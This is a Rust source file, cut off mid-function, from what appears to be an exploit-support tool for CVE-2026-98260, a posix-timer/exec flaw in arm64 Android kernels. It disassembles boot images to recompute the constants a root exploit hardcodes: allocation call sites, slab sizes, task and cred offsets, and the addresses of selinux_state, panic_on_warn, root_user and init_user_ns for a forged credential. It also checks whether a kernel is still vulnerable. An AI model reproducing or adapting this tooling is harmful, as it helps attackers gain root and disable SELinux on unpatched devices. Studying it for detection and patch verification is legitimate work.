// SPDX-License-Identifier: Apache-2.0

//! CVE-2026-98260 per-build derivation.
//!
//! Everything the exploit hardcodes is recomputed here from a `boot.img` /
//! arm64 `Image`:
//!
//! * the two tracepoint call sites (`do_timer_create+0x94`,
//!   `copy_process`'s `task_struct_cachep` allocation) that `timer.c` matches
//!   with `& 0x1fffff`,
//! * the six link-time data symbols copied into the fake cred,
//! * the BTF struct layout / slab sizes behind `OFF_TASK_CRED`, `CRED_REQ`,
//!   `CRED_ALLOC`, `TIMER_ALLOC`, `TASK_ALLOC_BYTES`,
//! * whether the vulnerable exec/posix-timer ordering
//!   (`begin_new_exec()` cleans the timerqueue only after the fallible
//!   operations) is still present.

use std::collections::{BTreeMap, HashMap};
use std::path::Path;
use std::sync::LazyLock;

use regex::Regex;

use crate::boot::BootImage;
use crate::btf::Btf;
use crate::cmdline::TaskStructBootarg;
use crate::disasm::disassemble_range;
use crate::error::{ExtractError, Result};
use crate::timer::facts::{self, CredLayout, RuntimeFacts, Source, Template};
use crate::ikconfig;
use crate::kallsyms::{self, Kallsyms};
use crate::kallsyms_finder;

/// `timer.c` masks the leaked trace call site with `& 0x1fffff`.
pub const LOW21_MASK: u64 = 0x1f_ffff;
/// arm64 GKI data cache line: SLUB rounds `SLAB_HWCACHE_ALIGN` caches to it
/// (`cred_jar` in kernel/cred.c, `task_struct_cachep` in kernel/fork.c).
pub const CACHE_LINE: u64 = 64;

/// Upper bound for one disassembled range, matching `disasm`'s own cap.
const MAX_FUNC: u64 = 0x20_000;

/// Function bodies whose behaviour decides exploitability.
const TIMER_CLEANUP_CALLS: &[&str] = &[
    "posix_cpu_timers_exit",
    "exit_itimers",
    "flush_itimer_signals",
];
/// The operations that may fail between `de_thread()` and the timer cleanup.
/// `exec_mmap` returning `-EINTR` is one of the failure points; 5.10 keeps the
/// other three inlined, so `exec_mmap` is that family's only visible anchor.
const FALLIBLE_CALLS: &[&str] = &[
    "unshare_files",
    "set_mm_exe_file",
    "exec_mmap",
    "exec_task_namespaces",
];
/// Reported in the call order but neither cleanup nor fallible.
const CONTEXT_CALLS: &[&str] = &["de_thread"];

/// `timer.c` macro name -> kernel data symbol.
const DATA_SYMBOLS: &[(&str, &str)] = &[
    ("SELINUX_STATE_STATIC", "selinux_state"),
    ("PANIC_ON_WARN_STATIC", "panic_on_warn"),
    ("ROOT_USER_STATIC", "root_user"),
    ("INIT_USER_NS_STATIC", "init_user_ns"),
    ("INIT_UCOUNTS_STATIC", "init_ucounts"),
    ("INIT_GROUPS_STATIC", "init_groups"),
];

// ---------------------------------------------------------------------------
// instruction text helpers
// ---------------------------------------------------------------------------

static RE_BL: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)^bl\s+0x([0-9a-f]+)$").unwrap());

static RE_UNCOND_B: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)^b\s+0x([0-9a-f]+)$").unwrap());

static RE_CBZ: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)^(cbz|cbnz)\s+(x\d+|w\d+),\s*0x([0-9a-f]+)$").unwrap()
});

static RE_LDAR: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)^ldar\s+x(\d+),\s*\[x\d+(?:,\s*#0x[0-9a-f]+)?\]$").unwrap()
});

static RE_ADRP: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)^adrp\s+x(\d+),\s*0x([0-9a-f]+)$").unwrap());

static RE_LDR_X: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)^ldr\s+x(\d+),\s*\[x(\d+)(?:,\s*#(0x[0-9a-f]+))?\]$").unwrap()
});

static RE_ADD_X: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)^add\s+x(\d+),\s*x(\d+),\s*#(0x[0-9a-f]+)$").unwrap());

static RE_MOV_X: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)^mov\s+x(\d+),\s*x(\d+)$").unwrap());

static RE_STR_X0: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)^str\s+x0,\s*\[x(\d+)(?:,\s*#(0x[0-9a-f]+))?\]$").unwrap()
});

/// Hex literal from an instruction operand or a `#define`, with or without
/// the `0x` prefix that the individual capture groups may or may not keep.
fn hex(text: &str) -> Option<u64> {
    let trimmed = text.trim();
    let digits = trimmed
        .strip_prefix("0x")
        .or_else(|| trimmed.strip_prefix("0X"))
        .unwrap_or(trimmed);
    if digits.is_empty() {
        return None;
    }
    u64::from_str_radix(digits, 16).ok()
}

/// A disassembled range: `lines[i]` sits at `start + 4*i` (arm64 is fixed width).
pub struct Code {
    pub start: u64,
    pub lines: Vec<String>,
}

impl Code {
    pub fn addr(&self, index: usize) -> u64 {
        self.start + index as u64 * 4
    }

    pub fn index_of(&self, addr: u64) -> Option<usize> {
        if addr < self.start || addr >= self.addr(self.lines.len()) || (addr - self.start) % 4 != 0
        {
            return None;
        }
        Some(((addr - self.start) / 4) as usize)
    }

    pub fn end(&self) -> u64 {
        self.addr(self.lines.len())
    }

    /// `bl` targets in program order, as `(index, target)`.
    pub fn calls(&self) -> Vec<(usize, u64)> {
        let mut out = Vec::new();
        for (index, line) in self.lines.iter().enumerate() {
            if let Some(caps) = RE_BL.captures(line) {
                if let Some(target) = hex(&caps[1]) {
                    out.push((index, target));
                }
            }
        }
        out
    }

    fn call_target(&self, index: usize) -> Option<u64> {
        RE_BL
            .captures(&self.lines[index])
            .and_then(|caps| hex(&caps[1]))
    }
}

pub fn disassemble_function(kernel: &[u8], start: u64, end: u64) -> Result<Code> {
    let stop = end.min(start.saturating_add(MAX_FUNC));
    if stop <= start {
        return Err(ExtractError::new(format!(
            "function at 0x{start:x} has no extent (next symbol 0x{end:x})"
        )));
    }
    let lines = disassemble_range(kernel, start as usize, stop as usize)?;
    if lines.is_empty() {
        return Err(ExtractError::new(format!("no instructions at 0x{start:x}")));
    }
    Ok(Code { start, lines })
}

// ---------------------------------------------------------------------------
// symbols
// ---------------------------------------------------------------------------

/// Link-time symbols rebased onto `_text`, so every address we derive is a
/// file offset inside the uncompressed Image and can be turned back into a
/// runtime address with `text_base + offset`.
pub struct Symbols {
    text_base: u64,
    table: BTreeMap<String, u64>,
    sorted: Vec<u64>,
}

impl Symbols {
    pub fn new(ks: &Kallsyms) -> Result<Self> {
        let text_base = kallsyms::unique(&ks.symbols, "_text")
            .ok_or_else(|| ExtractError::new("kallsyms has no unique _text"))?;
        let mut table = BTreeMap::new();
        for (name, values) in &ks.symbols {
            if values.len() == 1 {
                table.insert(
                    name.clone(),
                    (*values.iter().next().unwrap()).wrapping_sub(text_base),
                );
            }
        }
        let mut sorted: Vec<u64> = table.values().copied().collect();
        sorted.sort_unstable();
        sorted.dedup();
        Ok(Self {
            text_base,
            table,
            sorted,
        })
    }

    pub fn text_base(&self) -> u64 {
        self.text_base
    }

    /// The symbol table as the shared `RelSymbols` view, for derivations that
    /// live outside this module (the image cache sizes).
    pub fn rel_map(&self) -> crate::derive::RelSymbols {
        self.table
            .iter()
            .map(|(name, rel)| (name.clone(), std::collections::BTreeSet::from([*rel])))
            .collect()
    }

    pub fn sorted(&self) -> &[u64] {
        &self.sorted
    }

    pub fn names(&self) -> impl Iterator<Item = &String> {
        self.table.keys()
    }

    pub fn rel(&self, name: &str) -> Option<u64> {
        if let Some(rel) = self.table.get(name) {
            return Some(*rel);
        }
        // LTO builds internalise static functions as `<name>.llvm.<hash>`
        // (the -mi 6.1.138 image's posix_cpu_timer_del). Accept exactly one
        // such clone; two candidates are ambiguous and stay unresolved.
        let prefix = format!("{name}.llvm.");
        let mut found: Option<u64> = None;
        for (candidate, rel) in self.table.range(prefix.clone()..) {
            if !candidate.starts_with(&prefix) {
                break;
            }
            if found.is_some() {
                return None;
            }
            found = Some(*rel);
        }
        found
    }

    pub fn require(&self, name: &str) -> Result<u64> {
        self.rel(name)
            .ok_or_else(|| ExtractError::new(format!("kallsyms has no unique symbol {name}")))
    }

    pub fn abs(&self, rel: u64) -> u64 {
        self.text_base.wrapping_add(rel)
    }

    /// End of the symbol's extent: the next symbol, capped at `MAX_FUNC`.
    pub fn extent(&self, rel: u64) -> u64 {
        let next = self
            .sorted
            .iter()
            .copied()
            .find(|&candidate| candidate > rel)
            .unwrap_or(rel + MAX_FUNC);
        next.min(rel.saturating_add(MAX_FUNC))
    }
}

// ---------------------------------------------------------------------------
// tracepoint call sites
// ---------------------------------------------------------------------------

/// Locate `kmem_cache_alloc*(cachep, ...)` inside one function and return the
/// recorded call site (`bl` address + 4).
///
/// The kernel loads the cache pointer, sets the gfp argument, then calls the
/// allocator; we track `adrp`/`add`/`ldr` to recognise the exact cache and take
/// the next `bl` as the allocation.
pub fn find_cache_alloc_site(code: &Code, cachep: u64, alloc_fns: &[u64]) -> Option<u64> {
    let mut adrp: HashMap<u8, u64> = HashMap::new();
    let mut loaded: HashMap<u8, u64> = HashMap::new();
    let mut pending: Option<u8> = None;

    for (index, line) in code.lines.iter().enumerate() {
        if let Some(caps) = RE_ADRP.captures(line) {
            let reg: u8 = caps[1].parse().ok()?;
            // A fresh `adrp` overwrites the register; an earlier `add`-derived
            // address for the same register must not shadow it (6.12.23 reuses
            // x8 between the timer-type table and `posix_timers_cache`).
            if pending == Some(reg) {
                pending = None;
            }
            loaded.remove(&reg);
            adrp.insert(reg, hex(&caps[2])?);
            continue;
        }
        if let Some(caps) = RE_ADD_X.captures(line) {
            let dst: u8 = caps[1].parse().ok()?;
            let src: u8 = caps[2].parse().ok()?;
            if pending == Some(dst) {
                pending = None;
            }
            let base = loaded.get(&src).or_else(|| adrp.get(&src)).copied();
            match base {
                Some(base) => {
                    loaded.insert(dst, base + hex(&caps[3])?);
                }
                None => {
                    loaded.remove(&dst);
                    adrp.remove(&dst);
                }
            }
            continue;
        }
        if let Some(caps) = RE_LDR_X.captures(line) {
            let dst: u8 = caps[1].parse().ok()?;
            let src: u8 = caps[2].parse().ok()?;
            let imm = caps.get(3).and_then(|m| hex(m.as_str())).unwrap_or(0);
            // The load replaces the destination register's contents: an
            // earlier cache-pointer match on it is stale unless this load
            // reloads the same cache.
            if pending == Some(dst) {
                pending = None;
            }
            if let Some(base) = loaded.get(&src).or_else(|| adrp.get(&src)).copied() {
                let value = base + imm;
                if value == cachep {
                    pending = Some(dst);
                }
            }
            loaded.remove(&dst);
            adrp.remove(&dst);
            continue;
        }
        if let Some(caps) = RE_MOV_X.captures(line) {
            // 5.10's dup_task_struct loads the cache into x8 and moves it to
            // x0 just before the call; follow the move.
            let dst: u8 = caps[1].parse().ok()?;
            let src: u8 = caps[2].parse().ok()?;
            if pending == Some(src) {
                pending = Some(dst);
            } else if pending == Some(dst) {
                pending = None;
            }
            continue;
        }
        if let Some(target) = code.call_target(index) {
            if pending.is_some() {
                // The cache pointer is the allocator's first argument.
                if pending == Some(0) && alloc_fns.contains(&target) {
                    return Some(code.addr(index) + 4);
                }
                pending = None;
            }
        }
    }
    None
}

// ---------------------------------------------------------------------------
// vulnerability checks
// ---------------------------------------------------------------------------

#[derive(Debug, Clone)]
pub struct ExecOrder {
    /// Calls to the tracked functions, in program order.
    pub calls: Vec<(String, u64)>,
    /// True when the POSIX timer cleanup runs before the first fallible step.
    pub cleanup_first: bool,
    /// False when either the cleanup or the fallible step could not be located.
    pub known: bool,
}

/// Fixed kernels clean the timerqueue right after `de_thread()`
/// (upstream commit acb03d388181, stable d9ae467e617c); vulnerable kernels do
/// it after `exec_task_namespaces()`.
pub fn check_exec_timer_order(code: &Code, syms: &Symbols) -> ExecOrder {
    let mut tracked: HashMap<u64, String> = HashMap::new();
    for name in TIMER_CLEANUP_CALLS
        .iter()
        .chain(FALLIBLE_CALLS)
        .chain(CONTEXT_CALLS)
    {
        if let Some(rel) = syms.rel(name) {
            tracked.insert(rel, (*name).to_string());
        }
    }
    let mut calls = Vec::new();
    for (index, target) in code.calls() {
        if let Some(name) = tracked.get(&target) {
            calls.push((name.clone(), code.addr(index)));
        }
    }
    let cleanup = calls
        .iter()
        .position(|(name, _)| TIMER_CLEANUP_CALLS.contains(&name.as_str()));
    let fallible = calls
        .iter()
        .position(|(name, _)| FALLIBLE_CALLS.contains(&name.as_str()));
    let known = cleanup.is_some() && fallible.is_some();
    let cleanup_first = match (cleanup, fallible) {
        (Some(cleanup), Some(fallible)) => cleanup < fallible,
        _ => false,
    };
    ExecOrder {
        calls,
        cleanup_first,
        known,
    }
}

#[derive(Debug, Clone)]
pub struct TimerDelCheck {
    /// `pid_task()` returning NULL leaves the node queued when this is true.
    pub leaves_node_queued: bool,
    /// Target of the NULL branch taken after `pid_task()`.
    pub null_path: u64,
    /// Whether that path dequeues the timer node.
    pub dequeues: bool,
}

/// `posix_cpu_timer_del()`: on `pid_task() == NULL` the vulnerable code jumps
/// straight to the `put_pid()` exit, leaving `cpu_timer.node` linked.
///
/// The check accepts both compiler shapes: an out-of-line `bl pid_task`
/// followed by the NULL test (6.1/6.12), and the inlined form where the
/// task list head is read with `ldar` and immediately null-tested (5.10).
/// The dequeue may itself be inlined (`timerqueue_del` -> `rb_erase`).
pub fn check_posix_cpu_timer_del(
    code: &Code,
    pid_task: Option<u64>,
    dequeue_calls: &[Option<u64>],
    unlock: Option<u64>,
) -> Option<TimerDelCheck> {
    let null_path = match pid_task.and_then(|pid_task| {
        code.calls()
            .into_iter()
            .find(|&(_, target)| target == pid_task)
    }) {
        Some((call_index, _)) => branch_target(code, call_index + 1)?,
        None => inlined_null_path(code)?,
    };

    let mut index = code.index_of(null_path)?;
    let mut hops = 0;
    let mut dequeues = false;
    while index < code.lines.len() {
        if let Some(target) = code.call_target(index) {
            if dequeue_calls.iter().any(|call| *call == Some(target)) {
                dequeues = true;
                break;
            }
            if Some(target) == unlock {
                break;
            }
        } else if code.lines[index].starts_with("ret") {
            break;
        } else if let Some(caps) = RE_UNCOND_B.captures(&code.lines[index]) {
            hops += 1;
            if hops > 8 {
                break;
            }
            index = hex(&caps[1]).and_then(|addr| code.index_of(addr))?;
            continue;
        }
        index += 1;
    }
    Some(TimerDelCheck {
        leaves_node_queued: !dequeues,
        null_path,
        dequeues,
    })
}

/// The target of the conditional branch at `index` (NULL-side), or the
/// fall-through instruction when the branch tests "not NULL".
fn branch_target(code: &Code, index: usize) -> Option<u64> {
    let caps = RE_CBZ.captures(code.lines.get(index)?)?;
    let target = hex(&caps[3])?;
    Some(if caps[1].eq_ignore_ascii_case("cbz") {
        target
    } else {
        code.addr(index + 1)
    })
}

// ---------------------------------------------------------------------------
// exec trigger shape
// ---------------------------------------------------------------------------

/// How `exec_mmap()` can be made to fail after `de_thread()`.
///
/// The SIGKILL trigger needs the executable's mmap read lock to be killable:
/// 6.1+ takes `mmap_read_lock_killable(old_mm)`, so a pending fatal signal
/// returns `-EINTR`. 5.10/5.15 take the non-killable lock and only fail when
/// the old mm is being dumped (`old_mm->core_state != NULL`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum TriggerShape {
    /// `down_read_killable` / `mmap_read_lock_killable` in `exec_mmap`.
    Killable,
    /// Non-killable read lock plus the `old_mm->core_state` test.
    CoreState,
    /// No recognised read-lock shape (fail closed; not a silent default).
    Unknown,
}

impl TriggerShape {
    pub fn as_str(self) -> &'static str {
        match self {
            TriggerShape::Killable => "killable",
            TriggerShape::CoreState => "core_state",
            TriggerShape::Unknown => "unknown",
        }
    }
}

#[derive(Debug, Clone)]
pub struct TriggerCheck {
    pub shape: TriggerShape,
    /// Where the evidence was looked for: `exec_mmap`, or `begin_new_exec`
    /// when the compiler inlined `exec_mmap` into its caller.
    pub function: String,
    /// The read-lock call that was found: symbol name and call site.
    pub lock_call: Option<(String, u64)>,
    /// The `core_state` test's load instruction, when the shape is CoreState.
    pub core_state_test: Option<u64>,
}

/// Classify `exec_mmap`'s read-lock shape from the image.
///
/// Prefers the out-of-line `exec_mmap`; when the symbol is absent (a compiler
/// that inlined it, common on 6.6/6.12) the same shape is looked for inside
/// `begin_new_exec`. Never guesses: no evidence is `Unknown`.
pub fn check_trigger_shape(kernel: &[u8], syms: &Symbols) -> TriggerCheck {
    for function in ["exec_mmap", "begin_new_exec"] {
        let Some(start) = syms.rel(function) else {
            continue;
        };
        let Ok(code) = disassemble_function(kernel, start, syms.extent(start)) else {
            continue;
        };
        if let Some(check) = trigger_in(&code, syms, function) {
            return check;
        }
        if function == "exec_mmap" {
            // Out of line: begin_new_exec does not carry the inlined shape,
            // so the answer is genuinely unknown for this image.
            return TriggerCheck {
                shape: TriggerShape::Unknown,
                function: function.to_string(),
                lock_call: None,
                core_state_test: None,
            };
        }
    }
    TriggerCheck {
        shape: TriggerShape::Unknown,
        function: "none".to_string(),
        lock_call: None,
        core_state_test: None,
    }
}

fn trigger_in(code: &Code, syms: &Symbols, function: &str) -> Option<TriggerCheck> {
    let killable: Vec<(&str, u64)> = ["down_read_killable", "mmap_read_lock_killable"]
        .iter()
        .filter_map(|name| syms.rel(name).map(|rel| (*name, rel)))
        .collect();
    let plain: Vec<(&str, u64)> = [
        "__down_read",
        "down_read",
        "mmap_read_lock",
        "rwsem_down_read_slowpath",
    ]
    .iter()
    .filter_map(|name| syms.rel(name).map(|rel| (*name, rel)))
    .collect();
    let calls = code.calls();
    if let Some((index, target)) = calls
        .iter()
        .find(|(_, target)| killable.iter().any(|(_, rel)| rel == target))
    {
        let name = killable
            .iter()
            .find(|(_, rel)| rel == target)
            .map(|(name, _)| (*name).to_string())
            .unwrap_or_default();
        return Some(TriggerCheck {
            shape: TriggerShape::Killable,
            function: function.to_string(),
            lock_call: Some((name, code.addr(*index))),
            core_state_test: None,
        });
    }
    for (index, target) in calls {
        let Some((name, _)) = plain.iter().find(|(_, rel)| *rel == target) else {
            continue;
        };
        // The core_state test follows the read lock before the next call.
        let limit = (index + 16).min(code.lines.len());
        for cursor in index + 1..limit {
            if code.call_target(cursor).is_some() {
                break;
            }
            if let Some(test) = ldr_branch_pair(code, cursor) {
                return Some(TriggerCheck {
                    shape: TriggerShape::CoreState,
                    function: function.to_string(),
                    lock_call: Some(((*name).to_string(), code.addr(index))),
                    core_state_test: Some(test),
                });
            }
        }
        return Some(TriggerCheck {
            shape: TriggerShape::Unknown,
            function: function.to_string(),
            lock_call: Some(((*name).to_string(), code.addr(index))),
            core_state_test: None,
        });
    }
    None
}

/// An `ldr xT, [..]` followed within two instructions by a `cbz/cbnz xT`
/// test, whose target leads to the function's `-EINTR` exit on the
/// `core_state` shape. 5.10 tests it immediately; 5.15 puts one `add`
/// between the load and the branch.
fn ldr_branch_pair(code: &Code, index: usize) -> Option<u64> {
    let load = RE_LDR_X.captures(code.lines.get(index)?)?;
    let reg = format!("x{}", &load[1]);
    for ahead in 1..=2 {
        let Some(branch) = RE_CBZ.captures(code.lines.get(index + ahead)?) else {
            continue;
        };
        if branch[2].trim() == reg {
            return Some(code.addr(index));
        }
        return None;
    }
    None
}

/// The `pid_task()` NULL path when the call is inlined: the RCU task-list
/// head load (`ldar`) is followed immediately by the NULL test. Takes the
/// first such pair inside `posix_cpu_timer_del`.
fn inlined_null_path(code: &Code) -> Option<u64> {
    for index in 0..code.lines.len().saturating_sub(1) {
        let Some(load) = RE_LDAR.captures(&code.lines[index]) else {
            continue;
        };
        let Some(branch) = RE_CBZ.captures(&code.lines[index + 1]) else {
            continue;
        };
        if branch[2].trim() != format!("x{}", &load[1]) {
            continue;
        }
        return branch_target(code, index + 1);
    }
    None
}

// ---------------------------------------------------------------------------
// layout / sizes
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy)]
pub struct Layout {
    pub task_cred: u32,
    pub cred_uid: u32,
    pub sizeof_task: u32,
    pub sizeof_cred: u32,
    pub sizeof_kitimer: u32,
}

#[derive(Debug, Clone, Copy)]
pub struct Sizes {
    /// `posix_timers_cache`: the create-site request size, no
    /// `SLAB_HWCACHE_ALIGN`. Usually `sizeof(struct k_itimer)`, but the image's
    /// argument is authoritative (`alloc-request` domain).
    pub timer_alloc: u64,
    /// `cred_jar`: the create-site request size. Usually `sizeof(struct cred)`,
    /// but a vendor build may pass another size (iQOO 12: 184 vs 176).
    pub cred_req: u64,
    /// `cred_jar`: SLUB size, the request rounded by the create flags.
    pub cred_alloc: u64,
    /// `task_struct_cachep`: the create-site request size (or
    /// `arch_task_struct_size`'s runtime value, measured from slabinfo).
    pub task_bytes: u64,
}

fn align_up(value: u64, align: u64) -> u64 {
    if align == 0 {
        return value;
    }
    value.div_ceil(align) * align
}

/// SLUB size of `SLAB_HWCACHE_ALIGN` caches on arm64 GKI.
pub fn hwcache_size(size: u64) -> u64 {
    align_up(size, CACHE_LINE)
}

/// Size of a cache built without `SLAB_HWCACHE_ALIGN` (word alignment).
pub fn plain_cache_size(size: u64) -> u64 {
    align_up(size, 8)
}

// ---------------------------------------------------------------------------
// derived facts
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, Copy)]
pub struct TraceSites {
    pub timer_site: u64,
    pub copy_process_site: u64,
}

impl TraceSites {
    pub fn timer_low21(self) -> u64 {
        self.timer_site & LOW21_MASK
    }

    pub fn copy_process_low21(self) -> u64 {
        self.copy_process_site & LOW21_MASK
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Verdict {
    /// Root cause present; the shipped binary runs only if every constant matches.
    Vulnerable,
    /// Upstream fix (`posixtimer_exec` right after `de_thread`) is present.
    Patched,
    /// A check could not be performed; never reported as `patched`.
    Unknown(String),
}

/// Which layout source `analyze` may use, in preference order.
#[derive(Debug, Clone, Default)]
pub struct Options {
    /// Run only the two vulnerability checks (no sites, no data, no layout).
    pub detect_only: bool,
    /// Derive sites/data/checks, but no struct layout.
    pub no_layout: bool,
    /// Labelled no-BTF template name (`5.10`).
    pub layout_template: Option<String>,
    /// Explicit `field=value` layout overrides.
    pub overrides: BTreeMap<String, u64>,
    /// Runtime facts (the QEMU/device fact file).
    pub runtime: Option<RuntimeFacts>,
    /// The `android_arch_task_struct_size=` delta resolved from the kernel
    /// command-line carriers (dynamic task_struct builds only). `None` when
    /// the caller has no settled command line.
    pub task_struct_bootarg: Option<TaskStructBootarg>,
    /// `lsm=` command-line token (overrides CONFIG_LSM's LSM order).
    pub cmdline_lsm: Option<String>,
    /// `security=` command-line token (legacy major LSM selection).
    pub cmdline_security: Option<String>,
    /// `selinux=0` on the kernel command line disables SELinux.
    pub cmdline_selinux_off: bool,
}

#[derive(Debug)]
pub struct Facts {
    pub release: Option<String>,
    pub text_base: u64,
    pub sites: TraceSites,
    /// Macro name -> absolute link-time address.
    pub data_symbols: BTreeMap<String, u64>,
    pub layout: Layout,
    pub sizes: Sizes,
    pub order: ExecOrder,
    pub del: TimerDelCheck,
    pub verdict: Verdict,
}

/// Everything the analysis could establish, with the source of each profile
/// field. Missing fields are recorded, not fatal — the verdict decides.
#[derive(Debug)]
pub struct Analysis {
    pub release: Option<String>,
    pub text_base: Option<u64>,
    pub symbol_count: usize,
    pub has_btf: bool,
    pub has_ikconfig: bool,
    pub config: BTreeMap<String, String>,
    pub sites: Option<TraceSites>,
    /// Macro name -> absolute link-time address; `None` when the symbol is absent.
    pub data_symbols: BTreeMap<String, Option<u64>>,
    pub layout: Option<Layout>,
    pub cred: Option<CredLayout>,
    pub sizes: Option<Sizes>,
    /// `fork_init` loads `arch_task_struct_size` from a runtime variable
    /// (CONFIG_GKI_DYNAMIC_TASK_STRUCT_SIZE): the cache size is selected by
    /// the kernel command line at boot.
    pub task_struct_dynamic: bool,
    /// `sizeof(struct task_struct)` (the base the dynamic vendor delta is
    /// added to), when the image is dynamic.
    pub task_struct_base: Option<u64>,
    pub timer_node_off: Option<u64>,
    pub trace_gfp_off: Option<u32>,
    pub trace_gfp_size: Option<u32>,
    /// Per profile field: where its value came from.
    pub sources: BTreeMap<String, Source>,
    /// Per profile field: the runtime check that agreed with it.
    pub corroborated: BTreeMap<String, Source>,
    /// Per profile field: two per-image sources disagreed; the value is
    /// withheld (the policy's `suspect` state).
    pub suspect: BTreeMap<String, String>,
    pub order: Option<ExecOrder>,
    pub del: Option<TimerDelCheck>,
    /// How `exec_mmap()` can be failed (the SIGKILL trigger's prerequisite).
    pub trigger: Option<TriggerCheck>,
    pub verdict: Verdict,
    pub runtime: Option<RuntimeFacts>,
    /// Required profile fields that could not be derived (from any source).
    pub missing: Vec<String>,
    pub warnings: Vec<String>,
    pub notes: Vec<String>,
}

impl Analysis {
    pub fn site(&self, field: &str) -> Option<u64> {
        let sites = self.sites?;
        match field {
            "timer_site" => Some(sites.timer_site),
            "copy_process_site" => Some(sites.copy_process_site),
            "timer_site_lower_21bit" => Some(sites.timer_low21()),
            "task_alloc_site_lower_21bit" => Some(sites.copy_process_low21()),
            "static_timer_site" => self.text_base.map(|base| base.wrapping_add(sites.timer_site)),
            _ => None,
        }
    }

    pub fn source(&self, field: &str) -> Option<Source> {
        self.sources.get(field).copied()
    }

    /// A profile field is `derived` when every required field has a source.
    pub fn is_derived(&self) -> bool {
        self.missing.is_empty()
    }

    /// Fields the real-path block needs; fills `missing`.
    pub fn check_real_path(&self) -> Vec<String> {
        let mut missing = Vec::new();
        for field in [
            "timer_site_lower_21bit",
            "timer_object_size",
            "cred_request_size",
            "cred_alloc_size",
            "cred_uid_offset",
            "trace.gfp_offset",
            "trace.gfp_size",
        ] {
            if !self.has_value(field) {
                missing.push(field.to_string());
            }
        }
        missing
    }

    /// Fields the fake-path block additionally needs.
    pub fn check_fake_path(&self) -> Vec<String> {
        let mut missing = self.check_real_path();
        for field in [
            "static_timer_site",
            "task_alloc_site_lower_21bit",
            "task_alloc_size",
            "task_cred_offset",
            "selinux_state",
            "panic_on_warn",
            "root_user",
            "init_user_ns",
            "init_groups",
            "cred_caps_offset",
            "cred_security_offset",
        ] {
            if !self.has_value(field) {
                missing.push(field.to_string());
            }
        }
        if self.cred.is_some_and(|cred| cred.ucounts_offset.is_some()) && !self.has_value("init_ucounts")
        {
            missing.push("init_ucounts".to_string());
        }
        missing
    }

    fn has_value(&self, field: &str) -> bool {
        if self.sites.is_some() {
            match field {
                "timer_site_lower_21bit" | "task_alloc_site_lower_21bit" | "static_timer_site" | "timer_site"
                | "copy_process_site" => return true,
                _ => {}
            }
        }
        if let Some(layout) = self.layout {
            match field {
                "cred_uid_offset" => return true,
                "task_cred_offset" => return layout.task_cred != 0,
                _ => {}
            }
        }
        if let Some(sizes) = self.sizes {
            match field {
                "timer_object_size" => return sizes.timer_alloc != 0,
                "cred_request_size" => return sizes.cred_req != 0,
                "cred_alloc_size" => return sizes.cred_alloc != 0,
                "task_alloc_size" => return sizes.task_bytes != 0,
                _ => {}
            }
        }
        if self.cred.is_some() {
            match field {
                "cred_caps_offset" => return true,
                "cred_security_offset" => return true,
                _ => {}
            }
        }
        if field == "trace.gfp_offset" {
            return self.trace_gfp_off.is_some();
        }
        if field == "trace.gfp_size" {
            return self.trace_gfp_size.is_some();
        }
        if let Some(value) = self.data_symbols.get(data_macro(field)) {
            return value.is_some();
        }
        self.sources.contains_key(field)
    }
}

/// Profile field name -> `DATA_SYMBOLS` macro name.
fn data_macro(field: &str) -> &str {
    match field {
        "selinux_state" => "SELINUX_STATE_STATIC",
        "panic_on_warn" => "PANIC_ON_WARN_STATIC",
        "root_user" => "ROOT_USER_STATIC",
        "init_user_ns" => "INIT_USER_NS_STATIC",
        "init_ucounts" => "INIT_UCOUNTS_STATIC",
        "init_groups" => "INIT_GROUPS_STATIC",
        other => other,
    }
}

fn low21_site(kernel: &[u8], syms: &Symbols, function: &str, cache_symbol: &str, alloc_fns: &[&str]) -> Option<(u64, String)> {
    let cache = syms.rel(cache_symbol)?;
    low21_site_rel(kernel, syms, function, cache, alloc_fns)
}

fn low21_site_rel(
    kernel: &[u8],
    syms: &Symbols,
    function: &str,
    cache: u64,
    alloc_fns: &[&str],
) -> Option<(u64, String)> {
    let function_rel = syms.rel(function)?;
    let code = disassemble_function(kernel, function_rel, syms.extent(function_rel)).ok()?;
    let fns: Vec<u64> = alloc_fns.iter().filter_map(|name| syms.rel(name)).collect();
    find_cache_alloc_site(&code, cache, &fns).map(|site| (site, function.to_string()))
}

/// Resolve the `posix_timers_cache` storage address. 6.18 stores the cache
/// pointer in a field of an anonymous `__timer_data` struct that clang splits
/// into `__timer_data.N` symbols, so the old symbol name is gone; read the
/// store after `kmem_cache_create` in `posixtimer_init` instead.
fn posix_cache_from_init(kernel: &[u8], syms: &Symbols) -> Option<u64> {
    let create_targets: Vec<u64> = [
        "kmem_cache_create_usercopy",
        "kmem_cache_create",
        "__kmem_cache_create_args",
    ]
    .iter()
    .filter_map(|name| syms.rel(name))
    .collect();
    if create_targets.is_empty() {
        return None;
    }
    let mut names: Vec<&String> = syms
        .names()
        .filter(|name| {
            (name.as_str() == "posixtimer_init"
                || name.starts_with("posixtimer_init.")
                || name.contains("init_posix_timers"))
                && !name.contains("__initcall")
                && !name.contains(".cfi")
                && !name.contains("sigqueue")
        })
        .collect();
    names.sort();
    for name in names {
        let Some(start) = syms.rel(name) else {
            continue;
        };
        let Ok(code) = disassemble_function(kernel, start, syms.extent(start)) else {
            continue;
        };
        let Some((call, _)) = code
            .calls()
            .into_iter()
            .find(|(_, target)| create_targets.contains(target))
        else {
            continue;
        };
        let mut pages: HashMap<u8, u64> = HashMap::new();
        for line in code.lines.iter().skip(call + 1) {
            if line.starts_with("bl ") || line.starts_with("ret") {
                break;
            }
            if let Some(caps) = RE_ADRP.captures(line) {
                if let (Ok(reg), Some(page)) = (caps[1].parse::<u8>(), hex(&caps[2])) {
                    pages.insert(reg, page);
                }
                continue;
            }
            if let Some(caps) = RE_STR_X0.captures(line) {
                let reg: u8 = caps[1].parse().ok()?;
